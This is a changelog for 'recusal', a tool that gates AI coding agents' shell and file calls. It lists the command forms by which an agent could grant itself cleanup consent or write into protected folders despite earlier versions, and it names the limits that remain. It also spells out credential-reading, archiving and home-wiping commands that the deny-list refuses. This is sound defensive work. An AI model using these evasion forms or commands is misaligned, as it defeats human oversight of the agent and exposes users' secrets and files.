- The terminal guard's form that sources a line from stdin now gives bash the line in a
  file, which every bash reads whole. Main's CI for 0.22.1 failed once on macOS where the
  line was piped to `source /dev/stdin`, which bash 3.2 may read as empty; the piped form
  runs where bash is 4 or newer.

## [0.22.1] - 2026-12-13

A PATCH release of the kernel. A review of the shipped 0.22.0 found calls the gate let
through that it should have refused: the agent could give itself the cleanup consent through
`recusal init` in forms the check did not read, a project's `protect` entry missed the same
folder spelled another way, and the Claude Code gate read a call's paths for the settings in
its own folder, not the one the event names. This release refuses them; each is listed
below, with what is still not read. The cleanup consent is now guarded where it is written:
`recusal init` writes it only after a yes typed at a terminal. **Existing projects:** nothing
to repair after 0.22.0. The gates `recusal init` writes are unchanged and use these fixes
once the package is upgraded; a gate written before 0.22 gets the fixes to `recusal init`,
not the settings ones. The plugin's vendored copy is regenerated. Each adapter stays on its
own version.

### Fixed

- **The cleanup consent needs a person at a terminal.** 0.22.0 let the agent give itself
  the consent in forms the `consent_self_grant` check did not read; run for real with an
  empty home folder, each of these wrote the cleanup entry: `recusal init --allow-cleanup
  yes # --allow-cleanup no` (an answer of no in a comment, or as a redirection's target), a
  yes after more than 1,024 characters of options, `{recusal,init} --allow-cleanup yes`,
  `xargs recusal <<< 'init --allow-cleanup yes'`, `echo init --allow-cleanup yes | xargs
  recusal 2>&1`, `bash -s <<< 'recusal init --allow-cleanup yes'`, `recusa?` or `$(echo
  rec)usal` for the program, and launchers the check did not name (`coverage run -m`, `pixi
  run`, `rye run`, `strace -f`, `su -c`, `tmux new`, `expect -c`). `recusal init
  --allow-cleanup yes` now asks for a confirmation and writes the entry only on a `y` or
  `yes` typed at an interactive terminal: stdin and stdout both a terminal (on Windows, a
  console; the null device answers `isatty()` as a terminal does, and is not one). Where
  they are not, it sets up the gate, writes nothing, says the grant needs a person at a
  terminal, and exits 1. This holds however recusal is started (`python -m recusal`,
  `python -Bmrecusal`, `python -c "from recusal.__main__ import main; main()" init ...`, a
  line piped to `source /dev/stdin` or to cmd, PowerShell's `& $env:R`, an alias), as every
  way reaches the code that writes the grant. `--allow-cleanup no` works with no terminal.
  For a setup with no one at a terminal, a person adds this entry to the `"allow"` list of
  the home folder's `.recusal.json` by hand: `{"rule": "destructive_command", "remove":
  ["build", "dist", "node_modules"]}`; the gate refuses the agent writing that file.

  The `consent_self_grant` check stays, and reads the plain forms: options to the end of the
  command, as a shell gives them (a comment and a redirection's target dropped) and as
  written, with no length cap; recusal run by `xargs` or `parallel`, which add words from
  stdin; a word the shell rewrites as init's answer or subcommand (`"$X"`, `recusal
  $X.py`); `$(which recusal) init`; what `find -exec` runs; and recusal among the words of a
  program that gives what it starts a terminal of its own, where the confirmation could be
  typed (`script`, `expect`, `unbuffer`, `screen`, `tmux`, `su`, `ssh`, cmd's `start`,
  `Start-Process`, Python's `pty`), to the end of that statement.

  **Limit:** a program that can type into a terminal it gave `init` can answer the
  confirmation. Of the supported hosts, Codex can: when a call asks for a terminal, Codex
  keeps the program open and sends it later input through `write_stdin`, which no hook
  sees, and the hook is not told whether a terminal was asked for. The Codex gate refuses
  the plain forms there (`recusal init` without `--allow-cleanup no`, and starting an
  interactive shell or interpreter), not a form the check does not read. Claude Code's
  `Bash` tool runs a command with no terminal (tested on Windows: neither stream is a
  console). **Not read** by the check, and with no terminal writing nothing: a name the
  shell completes or computes, a brace list, a wildcard subcommand, a runner it does not
  name (`coverage`, `pixi`, `rye`, `strace`, git's pager and alias, `rg --pre`), a script
  the agent writes and then runs, and `at`. Code the agent runs that calls the writer
  itself, or that opens a terminal of its own and answers the question (tested on Windows:
  a script driving `init` through the `winpty` module's console wrote the grant), was
  already beyond a command check.
- **A project's `protect` entry reads the same folder however a call spells it.** 0.22.0
  matched a path only as written, and under `"protect": ["infra/"]` let through `echo x >
  $PWD/infra/a.tf` (and `${PWD}`, `$(pwd)`, `` `pwd` ``), a path from the home folder (`~`,
  `$HOME`, `$env:USERPROFILE`, `%USERPROFILE%`), a Git Bash or WSL drive on Windows
  (`/c/...`), a long-path prefix (`\\?\C:\...`), and a name with the trailing dot Windows
  drops (`infra./a.tf`, `cd infra. && touch a`). A line that moved into a folder and then
  into one below it was read one folder deep (`cd a && cd b && cd c && echo x > f` under
  `a/b/c/`). Each is now read as the deny-list reads its own control paths, in a path and in
  an entry, and each folder a line moves into is read from the folders it moved into before
  it. Also read, found by a review of the first fix: the call's folder as `$( pwd )`,
  `$(pwd -P)`, `` `pwd -L` ``, `~+`, `${PWD%/}`, `${PWD:-.}`, `$(realpath .)`, `$(cd . &&
  pwd)`, cmd's `%CD%`, and PowerShell's `$PWD.Path` and `$(Get-Location)`; an option's
  value after a colon (`Set-Content -Path:infra\a.tf`); PowerShell's `FileSystem::`; an
  NTFS stream after a name (`infra::$INDEX_ALLOCATION/a.tf`, `infra:a.tf`); and a bare `cd`,
  which moves into the home folder. **Not read:** a path made by a wildcard, a brace list,
  or a variable or a command's output the line does not set (`${PWD%/*}`, `$(git rev-parse
  --show-toplevel)`), a Windows short name (`INFRA~1`), a value glued to a one-letter option
  (`curl -sSoinfra/a.tf`), a write by a program the gate does not read as writing (`git -C
  infra apply`, `make -C infra`, `tar -C infra`, `unzip -d infra`), a copy or link onto a
  folder that holds a protected one (`cp -r new .github`), and a write by a file tool other
  than Write, Edit, MultiEdit, NotebookEdit and `apply_patch`.
- **The protect check reads a bounded number of paths in one call.** In 0.22.0 one `protect`
  entry made the time to judge a call grow with the square of the line: `cd a && ` 500 times
  then `echo x > y` took 15.0 s with one entry. Claude Code before 2.1.295 lets a timed-out
  hook's call through. Each folder and each word is now read once, and a call is refused,
  naming which, never read in part, where its lines move into more than 64 folders, join
  more words with them than the deny-list joins (its `too_many_names` bound), or hold a line
  longer than 4,096 characters. **Lines now refused that 0.22.0 passed**, where a project
  file has a `protect` entry: a call whose lines that write, create, move or remove move into
  more than 64 folders in all.
- **A `protect` entry that would protect no folder is refused.** 0.22.0 accepted an entry
  holding a wildcard or a stray blank (`inf*`, `*`, ` infra`, `infra `), though an entry is
  matched as written and so protected nothing: `touch infra/x` passed under `inf*`, and
  `recusal doctor` said the project protects `inf*`. An entry holding `*`, `?`, `[`, `]`, `{`
  or `}`, or a name with a blank at either end, is now an error, as an entry that cannot be
  read is: the settings file refuses every call, naming the file and the entry's place
  (`protect[n]`), never its text. So is an entry holding a variable (`$PWD/infra`,
  `%TEMP%/x`) or a control character (a NUL, a new line), and on Windows one no folder there
  can have or that is not a folder's own name: a device name (`CON`, `nul/`, `COM1.txt`), a
  name of dots only (`...`), `<>"|` (`in|fra/`), a short name (`INFRA~1`). A blank or a dot
  inside a name (`my infra/`, `.github/`, `a.b/`) is read as before.
- **The Claude Code gate reads a call's paths for the settings in the folder the event says
  it runs in.** 0.22.0 read them from the folder the hook process started in, never from the
  event's `cwd`, which Claude Code sends with every event (the Codex gate moves into it).
  Started at the project root for a call made in a protected `infra/`, the gate let `echo x
  > a.tf` through, and granted `rm -rf build` as the root's cleanup though it would remove
  `infra/build`. `run_pretooluse_hook` now hands the event's `cwd`, for that one judgement,
  to the settings' `protect` entries and cleanup grants, which read a relative path from
  there, with a Windows long-path or device prefix taken off (`\\?\C:\...`). It does not
  move into that folder: the process's folder, a relative audit log or manifest, and the
  deny-list's own controls stay as in 0.22.0 (moving there, as the first fix did, read
  `manifest_policy("mcp-manifest.json")` and wrote `AuditLog("audit.jsonl")` from the
  event's folder; docs/COOKBOOK.md section 16 uses both). An event whose `cwd` is not an
  existing absolute folder is malformed and refused; an event without one is judged in the
  process's folder, as before. The gates `recusal init` writes for Claude Code and the
  plugin call this hook. **Not changed:** a policy an application embeds, called with a
  tool input that names its own folder, judges from the process's folder.
  The Claude Code gate judges its own control paths as the call names them, not from the
  event's folder, so a call made from inside `.claude` or `.git` that names a bare file
  (`echo x > settings.json` with the event's `cwd` in `.claude`) is not refused; the Codex
  gate refuses a writing call made inside those folders. (0.22.2 refuses such a call on
  Claude Code too; see its entry.)
- **A grant is on the record only where it let the call through.** With a home file granting
  `build` and a project `refuse` entry for `rm build`, 0.22.0 denied `rm -rf build` and its
  record's `settings_entries` named both entries, as though the grant had changed the
  decision. The cleanup grant and the `git clean` grant now take out the refusal they waive
  only where nothing else in the settings policy still refuses the call, by the rule `decide`
  applies; otherwise that refusal stays among the failures, and only the entries that refused
  the call are recorded. **Not changed:** where an application composes the settings policy
  beside another policy, the settings policy cannot know the other's answer, so a call the
  other refuses is denied with the grant on its record.
- **What the docs say.** The 0.22.0 entry below and the README said that with no settings
  file only creating a file at a protected control path was newly refused, and that a gate
  written before 0.22 keeps working as it did. With no settings file, 0.22.0 also refuses a
  write to `.recusal.json` and `recusal init` run by the agent without `--allow-cleanup no`,
  and a gate written before 0.22 uses the installed deny-list, so it refuses these too; both
  now say so. The README no longer says a home-file entry lets the cleanup "past the
  deny-list": it is past the `destructive_command` check only, directly under the project
  root, and not in the plugin or a Codex user gate. The README's and the action's `doctor`
  exit 2 now also names a gate that refuses every call (beside a settings file it cannot
  read), and the README's module table lists `recusal.settings`. `SECURITY.md` states what a
  `protect` entry and the consent check do not read, and no longer says the
  `credential_read` over-refusals are to be narrowed in 0.22.1: this release does not narrow
  them.

### Tested

- The terminal guard: `recusal init --allow-cleanup yes`, started with no terminal through
  `python -m recusal`, `python -Bmrecusal`, `python -c` (`main()` and `runpy`), a line piped
  to `source /dev/stdin`, a bash alias, a line piped to cmd, PowerShell's `& $env:R` and a
  PowerShell alias, and with both streams on the null device: none writes the grant.
- The consent check: 74 forms refused, each through the Claude Code and Codex gates `recusal
  init` writes and by the check itself, and 46 forms passed (0.22.0's tests held 55 and 21).
  The 41 ordinary lines the first fix refused (`git tag -a v0.22.1 -m "recusal init fix"`,
  `$TERRAFORM init`) pass the deny-list, the settings policy and the Claude Code gate. 47
  forms the first fix refused and this check no longer reads were run for real by the shell
  each is written for, with recusal on PATH and no terminal: none wrote the grant (42 ran on
  Windows; `pixi`, `rye`, `parallel` and `rg` were not installed, and Git's `strace` starts
  only Windows programs).
- The Claude Code hook started in one folder for a call made in another, with a relative
  manifest and audit log: the tool the call's folder pins is refused, the one the hook's
  folder pins allowed, and both records land in the hook's folder.
- Ordinary developer work: the 116 lines of `tests/fixtures/developer_day.json`; 114 pass and
  the same 2 known over-refusals are refused.
- The time to judge a call, on Windows with Python 3.12: `cd a && ` 500 times then `echo x >
  y`, with one `protect` entry, took 15.0 s on 0.22.0 (and passed, as it names no protected
  path) and is refused in 0.8 s; `cd a;` 816 times then `rm -rf ~`, with 64 entries, is
  refused in 1.2 s.
- The tests of the per-call record gave each caller its own policy, so they pass with the
  per-call variable replaced by one plain slot per policy. Two new tests share one policy
  between two threads, held together inside the policy call, and between two asyncio tasks
  in one thread; each fails under that change.
- **The checkers' PowerShell.** `tools/pwsh_check.py` and `tools/secret_check.py` now give
  the PowerShell they run a `PSModulePath`: the folder of the modules it ships with, first,
  and none of the other folders the machine's path names. Their PowerShell keeps no cache of
  what modules export, so each start worked that out again for the folders on the machine's
  path, in that path's order. On this project's Windows CI job the tests that start a real
  PowerShell took about 88 percent of a two-hour run, and one line's probe passed its 30
  seconds twice in the run for this release's merge. Neither checker's lines or figures
  change: `pwsh_check` with one seed gives the same report before and after (120 lines, 88
  protected writes, 88 refused).

## [0.22.0] - 2026-12-12

A MINOR release of the kernel under `STABILITY.md`: a settings file, `.recusal.json`, that a
person writes to change what the default deny-list does for them (Beta). With no settings
file, three things are newly refused: creating a file at a protected control path, a write
to `.recusal.json`, and `recusal init` run by the agent without `--allow-cleanup no`.
**Existing projects:** a gate written before 0.22 does not read settings files (`recusal
doctor` and `recusal init` say so where a settings file is present, and moving the gate aside
and running `recusal init` again writes one that does), but it uses the installed deny-list,
so it refuses these three too. The plugin's vendored copy is regenerated. Each adapter stays
on its own version.

### Added

- **The settings file (Beta).** Two places hold it: `.recusal.json` in the home folder, for
  every project, and `.recusal.json` at a project's root. A project's file only tightens:
  `protect` names folders a call may not change, and `refuse` names commands the deny-list
  lets through that are to be refused (`{"program": "npm", "words": ["publish"]}`). `allow`,
  which loosens, is read only from the home file, so a repository someone clones can never
  loosen the gate. Every gate `recusal init` writes reads it (Claude Code, and the Codex
  project and user gates), and so does the Claude Code plugin; a gate with no project root
  of its own (the Codex user gate, the plugin) reads the home file only. An application that embeds
  the policy builds it with `settings_policy(project_root)`; the settings are read once,
  when the policy is built, and an edit, revoking a permission included, applies only to a
  policy built after it.
- **Routine cleanup may be let through.** A home-file `allow` entry for `build`, `dist` or
  `node_modules` lets a recursive `rm` of that folder, directly under the project root, past
  the `destructive_command` refusal and nothing else. A separate home-file entry does the
  same for `git clean` with any of `-f`, `-d`, `-x`, each once, and no path; the record
  shows the entry and the invocation judged. A project's `protect` entry over the same
  folder wins. Recusal then defers: the host's own permission flow still decides whether
  the call runs. `recusal init` asks once, at a terminal only, whether to allow the routine
  cleanup, and only where the gate it leaves reads settings files and has a project root
  (`--allow-cleanup yes|no` answers it without asking; a `yes` elsewhere still writes it
  and says that gate does not use it); the `git clean` entry is never written by it. It
  adds the folders to an entry that already names cleanup folders where there is one, and
  writes only a file the gate's own reader accepts: where the result would be over a limit,
  nothing is written and `init` exits 1. The replacement is atomic; a last check before it
  writes nothing where the file has changed since it was read, best effort (an edit landing
  between that check and the move is replaced, and two `init` runs are not serialized).
  Granting is an operator's act: it writes with the permissions of whoever runs it, and
  the gate refuses `recusal init` run by the agent where it could grant (an answer other
  than `no`, or none, which a terminal the agent drives could give), by any path and
  through `python -m`, `py -m`, `uvx`, `pipx run`, `uv run` and the other launchers
  (`consent_self_grant`); `--allow-cleanup no` sets up a gate without it.
- **The record says which settings applied.** Where a settings file is in force, a recorded
  decision carries `settings_sha256`, `settings_sources` and, where an entry changed the
  decision, `settings_entries` naming it and its file. A refusal by a settings entry names
  the entry and the file.
- **`recusal doctor` checks the settings.** It recognises only the gates `recusal init`
  writes (any other is "could not be verified"), says which settings files are in force and
  what each entry does, warns where a gate written before 0.22 sits beside a settings file
  it ignores, and fails where a settings file cannot be read. A warning is now marked
  `[WARN]` (it was `[FAIL]` beside a passing verdict); a failure that refuses is `[FAIL]`.

### Changed

- **A settings file that cannot be read refuses every call**, naming the file and the place
  in it, never its contents: invalid JSON, a key written twice, an unknown key or rule, a
  file over 65,536 bytes, a list over 64 entries, or nesting too deep to read.
- **Creating a file at a protected control path is refused** (`touch`, `mkdir`, `md`,
  `mkfifo`, `mknod`), as is creating one inside a folder protected as a tree. Creating
  files elsewhere, and reading the protected path, are not.
- **A write to `.recusal.json` is refused**, by a file tool, a patch or a shell line, with or
  without a settings file: it is a control path, as the gate's own files are.
- **A `destructive_command` finding names its operations** (`context["operations"]`, for
  example `["rm -r"]`), so an exception never depends on a refusal's wording.
- **`recusal demo` and the command's description say what the gate is:** "a gate for agent
  tool calls", and the refusal "came from your policy, before the tool ran".

### Tested

- Ordinary developer work: 116 lines (Python packaging and tests, git, Node, databases,
  containers, files in the project); 114 pass and 2 are known over-refusals, listed in
  `tests/fixtures/developer_day.json`.
- An upgrade from the released 0.21.0 wheel to this release's wheel, in one project, for
  Claude Code and an audited Codex gate: the gates kept their decisions, and after `init`
  wrote new ones, `rm -rf build` changed from refused, to deferred with the home entry, to
  refused with the project's `protect` entry, with the gate, `doctor` and the verified
  audit log in agreement.
- The time a gate adds to each call on Windows: about 140 ms warm, 250 ms with no bytecode
  cache; Python's own start is 19 ms of it.

## [0.21.0] - 2026-12-11

A MINOR release of the kernel under `STABILITY.md`: the default deny-list adds the
`credential_read` check, which refuses a call that names a credential store
(`deny_list_policy(credential_reads=False)` turns it off), and `tools/secret_check.py`
measures it on your own machine. **Existing Claude Code projects:** nothing to repair
after 0.20.0. The plugin's vendored copy is regenerated. Each adapter stays on its own
version; the entries for the adapters are under Unreleased above.

### Added

- **`credential_read`: the default deny-list refuses a call that names a credential store
  (Beta).** A CRITICAL finding for a shell line (read as bash and as PowerShell) or a file
  tool's path that names one of 17 default stores: the AWS shared credentials file and the
  AWS CLI's caches, Google Cloud's application default credentials, gcloud's credential
  store, the Azure CLI's token cache and service principal secrets, OpenSSH private keys,
  `.netrc`, `.pgpass`, Git's stored credentials, the GitHub CLI's `hosts.yml`, the user's
  `.npmrc`, `.pypirc`, Docker's `config.json`, the kubeconfig, Terraform's
  `credentials.tfrc.json`, GnuPG's private keys, the Codex CLI's `auth.json` and Claude
  Code's `.credentials.json`. The rule judges names and opens no file; the record holds the
  store and the path as written, never a file's contents. It reads the home folder in the
  spellings `SECURITY.md` lists, the folders a line moves into (also `tar -C`, `git -C`,
  `env -C`, `$PWD`, bash's `~-` and `~+`), `printf -v`, bash's `$_`, an array's items
  (`f=(~/.ssh); tar czf x.tgz "${f[@]}"`), an array run as a command, as its items with the
  first the program (`cd ~/.ssh; a=(cat id_rsa); "${a[@]}"`; an array given new items is
  read with its earlier ones too, so `a=(cat id_rsa); a=(echo hi); "${a[@]}"` there is
  refused, a known over-refusal), a PowerShell provider item, a container's bind
  mount, a path `python -c` or `node -e` joins (`open(Path.home() / '.npmrc')`), a
  `KUBECONFIG` list, an MCP tool's `arguments` or `args`, and `Grep`'s `glob` below its
  `path`. A listing whose output a line hands on lists the folder the line stands in where
  it names none (`cd ~/.ssh; cat $(ls)`, `` cd ~/.ssh; cat `ls` ``, `Set-Location ~\.ssh; gc
  (gci)`), and a name worked out when the line runs, in a store's folder the line moved
  into, is any file there (`cd ~/.aws && cat $x`), as `cat ~/.aws/$x` is; the folder a move
  goes to, a positional parameter (`cat $2`), the `+` that joins two texts and a
  loop's own variable are never such a name, and the refusal's record names the path the
  line writes wherever it writes one. Where a command acts on one store and a variable is
  given another, the record names the one the command acts on (`f=(~/.ssh/id_rsa
  ~/.aws/credentials); cat ${f[1]}` names `~/.aws/credentials`): an array's item written by
  its number is read as that item, and bash's `name+=(...)` adds to the array. A known
  cost, to be narrowed in 0.22.1: such a worked-out name counts as a file in the folder
  for every program, so `cd ~/.ssh; ssh $host` and `cd ~/.kube; kubectl get pods -n $ns`
  are refused too, as is a quoted program text holding a `$` there (`cd ~/.aws && awk
  '{print $2}' config`, `cd ~/.ssh && sed -n '$p' x`), and the names a listing of the
  folder, or of the home folder, hands to `echo` (`cd ~/.ssh; ls | xargs echo`).
  `Set-Location (Join-Path $HOME '.ssh')` moves into the
  one folder the call builds, not into each of its parts. A listing of names, or a
  check that a file is there or of its metadata, passes, in a shell (`test -f`,
  `Test-Path`, also kept or tested by a PowerShell line, `$x = Test-Path X`, `if (Test-Path
  X) { 'yes' }`, and names only printed, `ls ~/.ssh | xargs echo`) and through a tool that gives names or metadata only (`Glob`, `LS`,
  `list_directory`, `get_file_info`); so does a private key given to `ssh` or `ssh-add`, a `chmod` or `icacls` that narrows a
  store's rights, and `--kubeconfig <path>` as a whole command. A non-key file given to
  `ssh -i` and a `chmod` that widens a store's mode are refused. `*.pub`, `~/.ssh/config`,
  `known_hosts`, `authorized_keys`, `~/.gitconfig`, `.env.example`, `.env.sample` and
  `.env.template` are never refused by it. Project `.env` files are off by default:
  `deny_list_policy(env_file_reads=True)` adds them, and `credential_reads=False` turns the
  rule off. It refuses more than reads (`ssh-keygen -f ~/.ssh/id_ed25519`, `cat ~/.npmrc`,
  `rm ~/.aws/credentials`), and it does not see a secret a program prints, a secret in an
  environment variable, a file that is not on the list, or a path the line works out only
  when it runs, or a store a vendor's own login tool writes (`aws configure`); the Windows
  folders of Terraform and GnuPG under `%APPDATA%` are not listed, nor is a home folder or
  the root spelled through `/proc/self/root`, Cygwin's `/cygdrive/c`, `GetFolderPath`
  given a number, or a share named by IPv6 (`\\[::1]\C$`). A store's file or folder
  written as its Windows short name (`CREDEN~1`, `AWS~1`) is read as the store, and so is a
  wildcard that names a store's folder (`tar czf x.tgz ~/.ss?`, `zip -r x.zip ~/.a*`,
  `Copy-Item ~\.a* x -Recurse`). Another user's home folder is a home folder however it is
  reached, wherever the gate's own home is: `/home/bob` and `~bob` written out, `~/../bob`,
  and a name read from a folder of home folders (`cd /home && tar czf x.tgz bob`, `tar -C
  /Users -czf x.tgz me`). A home folder holds the stores, so every item of one is
  refused too, whatever is on disk: `cp -r ~ /tmp/x`, `tar -c ~`, `rm -rf ~/*`, `gci ~
  -Force | Remove-Item`, a copy that empties its destination onto one (`rsync -a --delete
  /tmp/empty/ ~/`, robocopy's `/MIR` or `/PURGE`), and `cp -r . x`, `git add .` or `git
  add -A` run from the home folder itself. A store cannot be replaced, so a copy, a move
  or an unpacking into one of these folders is refused where what lands is not named on
  the line or is a store (`unzip x.zip -d ~`, `tar -xzf x.tgz -C ~`, `7z x x.7z -o$HOME`,
  `unrar`, `cpio -i`, `jar x`, `ar x`, `pax -r`, `python -m tarfile -e` and `git pull` run
  in one, in each spelling of their options and under a wrapper such as `sudo` or `nice`,
  a folder glued to its option, `tar -C/home/me`, `Expand-Archive` with no destination,
  which unpacks into a folder named as its archive, a file uncompressed onto a store,
  `gunzip ~/.aws/credentials.gz`, `cp -r /tmp/x/. ~`, `rsync -a /tmp/x/ ~`, `mv /tmp/.aws ~`, a wildcard or a
  trailing dot that may land as a store's folder, `cp -r /tmp/x/.aw? ~`, `cp -r
  /tmp/x/.ssh. ~`, a remote one, `scp -r host:.aws ~`, and anything put into `/home`,
  `C:\Users` or `~/..`); an unpacker or a copier outside these lists is judged by the
  names on its line only, as are the other git commands that write a work tree (`git
  merge`, `git stash pop`, `git reset --hard`, `git checkout -f`) run in a home folder and
  a store's folder copied into a drive's root (`cp -r /tmp/.aws /`). Files copied by name into a store's own folder pass where none may be a store
  (`cp id.pub ~/.ssh/`); a tree or a move into one is refused. A store's names and
  metadata pass (`gci ~\.ssh | % Name`, `(Get-Item ~\.aws\credentials).Length`). A
  download written onto a store (`curl -o`, `curl -sSo`, `wget -O`, `Invoke-WebRequest
  -OutFile`, `Start-BitsTransfer`, a download tool's `output_path`, and a file saved under
  its address's name in the folder the line moved into or the one `-P` or `--output-dir`
  names, `cd ~/.aws && curl -O https://x.example/credentials`, `wget -P ~ https://x.example/.npmrc`, or under a name
  the server gives, `curl -J`, in a store's folder), a link put there (`ln
  -sf`), an archive's member unpacked there, a file uncompressed there, the folder an
  unpacking writes into (`git -C ~ pull`, `unzip -qd ~`, `cpio -p ~`, `pax -rw x ~`) and a
  file tool's destination there (`rename`'s `new_path`, `copy_file`'s `dst`) are named as
  an overwrite. A search that names no folder (`cd ~ && grep -r x`, `ack x`, `git grep
  x`) is of the folder it stands in, `cd /` included; a `Grep`
  glob that leaves names out (`!*.pub`) or lists several (`*.pub,id_rsa`) is read as the
  host reads it; a file tool's path longer than 4,096 characters is refused where taking
  out its `.` and `x/..` parts does not bring it under. A home folder only listed or
  entered, given as a destination of named items that are no store (`cp report.pdf ~`),
  built on
  (`Join-Path`), or spelled in a prompt or a commit message passes. Every other folder that holds stores is
  judged the same way: one between a home folder and a store (`~/.config`, `~\AppData` and
  `~\AppData\Roaming`) and one above a home folder (`/home`, `/Users`, `C:\Users`, a
  drive's root, `/`), also named by a wildcard (`tar czf x.tgz ~/.c*`, `tar czf x.tgz
  /ho*`): `cp -r ~/.config /tmp/x`, `grep -r token /` and `find / -exec cat
  {} \;` are refused, `cp -r ~/.config/nvim /tmp/x` and `find / -name '*.log'` pass. A file or MCP tool that reads
  or moves one of these folders, or a home folder (`Grep`, `Read`, `read_file`,
  `move_file`), is refused as for a store's folder, and so is `Grep` with no `path` run in
  a home folder; a tool that lists names passes. The
  items of a store's folder handed to removal or overwriting are refused (`gci .codex |
  Remove-Item`). In the Codex gate's configuration, an `apply_patch` that adds, updates,
  deletes or moves a store's file is refused, judged as a `Write` of that file; a header
  in other spacing or case is read as its header, and one whose path cannot be read
  refuses the patch. A refusal
  names what the call does: `refusing copy of the AWS shared credentials file:
  ~/.aws/credentials` (read, copy, overwrite, move, remove, archive, write, send, edit,
  list, or `use` where the line does not say). The full list of limits is in
  `SECURITY.md`. Tested in `tests/test_deny_list_credentials.py` and, through a gate
  `recusal init --host codex --audit` writes, `tests/test_codex_patch_credentials.py`.
- **`tools/secret_check.py`: measure credential reads on your own machine.** It writes
  decoy stores into a throwaway folder, generates reads of them in bash, in Windows
  PowerShell and through the file tools, runs each one there with the home folder and the
  stores' variables pointed into that folder, and counts the reads that showed a decoy and
  that the deny-list passed (`MISSES`), together with the ordinary and key-use lines it
  refused. Forms no shell here may be given (a provider item, a bind mount, a home folder
  spelled another way, an MCP wrapper) are judged and never run, and one the deny-list
  passes counts as a miss too (`judged reads`). `--seed N` repeats a run, `--json` writes the cases, `--env-files` asks the
  deny-list with `env_file_reads=True`. Tested in `tests/test_secret_check.py`.
- **Cookbook recipe 26: a refund or payment above a limit needs a person**
  (`examples/amount_limit_policy.py`). `make_amount_limit(tool, field, limit)` defers an amount
  at or under a positive whole-cent limit and refuses one above it, or one it cannot read:
  missing, text, `True`, a fraction, zero or a negative number. It judges one call at a time;
  recipe 7 counts calls. The work of [@diversfn](https://github.com/diversfn), in
  [#415](https://github.com/philpaz/recusal/pull/415), who also wrote the customer-support
  agent worked example in [#397](https://github.com/philpaz/recusal/pull/397). Thank you!

### Changed

- **`secret_write_via_bash` no longer takes four ordinary names for secret files.** A line
  that copies or writes beside `.env.example`, `.env.sample`, `.env.template` or a public
  key (a name or a pattern that ends in `.pub`) was refused as a write that names a secret
  file (`cp .env.example ./out.txt`, `cp ~/.ssh/id_ed25519.pub ./copy.txt`). It now passes
  unless the line also holds a secret-looking name that is none of those four
  (`cp .env.example .env` is refused as before, and so are `.env.example.bak` and
  `id_rsa.pub.bak`). A redirection to one of them (`> .env.example`) is judged by
  `secret_redirect`, which is unchanged. Tested in `tests/test_deny_list_credentials.py`.

### Fixed

- **A long adversarial line is judged faster, with the same rulings.** The timing test,
  which allows each of its adversarial lines 0.5 seconds, failed on macOS: one line took
  0.64 seconds there. The credential rule read what a later command does for every word of
  a command rather than only where a word named something, so a long line was read in time
  that grew with the square of its length; a folder listing was read from disk again for
  each reading of a line; and the self-protection check joined every folder a line moves
  into with every word, though a join can name a protected path only where the folder or
  the word holds a part of one. Each is now worked out once in a call, or only where it can
  matter. The 0.5-second limit is unchanged. Over the 11,292 recorded calls no ruling
  changed; tests now check the shortcuts directly, including that nothing worked out from
  the current folder or the home folder is kept past its call. Later, two of the lines
  failed again on CI's slower runners, at 0.50 and 0.51 seconds. The PowerShell reader
  walked back through every earlier stage of a pipe for each stage, and worked out the
  same names again for each repeat of the same command; each is now worked out once, and
  counted in the same steps, so every cap it has refuses at the same point. Measured beside
  the reader before the change, on every reading the gate makes of 77,959 lines in both
  shells (665,206 readings), the output, the exception and the steps left were the same in
  every one; `tests/test_powershell_reader_steps.py` holds the steps and where the cap
  refuses a pipe. On this machine the slowest of those lines went from 0.20 to 0.14 seconds.

## [0.20.0] - 2026-12-07

A MINOR release of the kernel under `STABILITY.md`: it adds a Codex CLI hook
(`recusal init --host codex`), the `protected_tools` option of `deny_list_policy`, and the
two checkers `tools/bash_check.py` and `tools/pwsh_check.py`, and the deny-list refuses
more. **Existing Claude Code projects:** nothing to repair after 0.19.3. The plugin's
vendored copy is regenerated. Each adapter stays on its own version; the entries for the
adapters are under Unreleased above.

### Added

- **`deny_list_policy(protected_tools=...)`: the deny-list refuses switching off another
  control that runs beside it.** Each `ProtectedTool` names a tool's packages, its plugin
  names in Claude Code and the Codex CLI, its own programs and the environment variables it
  reads. A shell command is refused when it removes one of the packages (`npm`, `pnpm`,
  `yarn`, `bun`, `pip`, `pipx`, `uv`, `poetry`, `conda`, `brew`, `apt`, `dpkg`, `rpm`,
  `pacman`, `apk`, `nix`, `winget` and the others `_PACKAGE_VERBS` lists), removes or
  disables the plugin (`claude plugin` / `codex plugin` with `uninstall`, `remove`, `rm`,
  `disable` or `delete`), runs the tool's own program with an off word as its first word
  that is no option or as an option (`uninstall`, `--disable`, `stop` and the rest of
  `DEFAULT_OFF_SUBCOMMANDS`; a phrase such as `"hooks disable"` may be added), by any path
  and through `npx`, `node`, `python -m`, `sudo`, `env`, `timeout`, `Start-Process`, `iex`,
  a shell's `-c` and the other words that run a command, or sets, exports, unsets or
  overrides one of the variables (bash, fish, cmd and PowerShell forms, `env -u`, `env -i`
  and its other spellings, `setx`, `reg`, `launchctl`). The line is read as every other
  line is: quotes, escapes, `$'...'`, `$IFS`, cmd's `^`, redirections and `NAME=value` words
  before the command, and a word held in a variable for the line's first 16 assignments;
  past them, a line that reads a variable beside a word that may remove or switch off is
  refused. A line these rules cannot judge is refused. Installing or upgrading the package,
  listing it, reading the variable and a quoted `git commit` or `gh pr` message that
  mentions any of it are let through. The default is empty, so nothing changes until you
  name a tool; the tool's files still go in `protected_paths`. The gate's own package and
  Codex rules are now built from the same shared parts and rule as before:
  `tests/fixtures/self_protection_rulings.json` pins 210 of the gate's own lines check by
  check (`tools/pin_self_protection.py` writes it from the earlier commit's code, with each
  ruling changed on purpose named in it). Not read: a removal that names no
  package, a package manager it does not list, a package folder deleted by an unprotected
  path, a name or command worked out when the line runs, an off word later than the first
  word that is no option, and a setting changed inside the tool's own files; a heredoc's
  body is read as commands. Tested in `tests/test_deny_list_protected_tools.py`, including
  a time limit for each long line; described in `docs/HOWTO.md`.
- **The deny-list refuses two more ways around the gate's own rules.** `setx /M CODEX_HOME
  ...` (a switch before the name, which saves the variable for the whole machine) is
  refused like `setx CODEX_HOME ...`. And a program under a command key with its argument
  list beside it, the shape an MCP server's launch takes (`{"command": "pip", "args":
  ["uninstall", "recusal"]}`), is also judged as the joined command line.
- **`tools/bash_check.py`: check the deny-list against your own bash.** It generates shell
  lines that write one small file through quoting, escapes, `$'...'`, braces, wildcards, loop
  items and parameter forms, runs each in your bash inside a throwaway folder of decoy
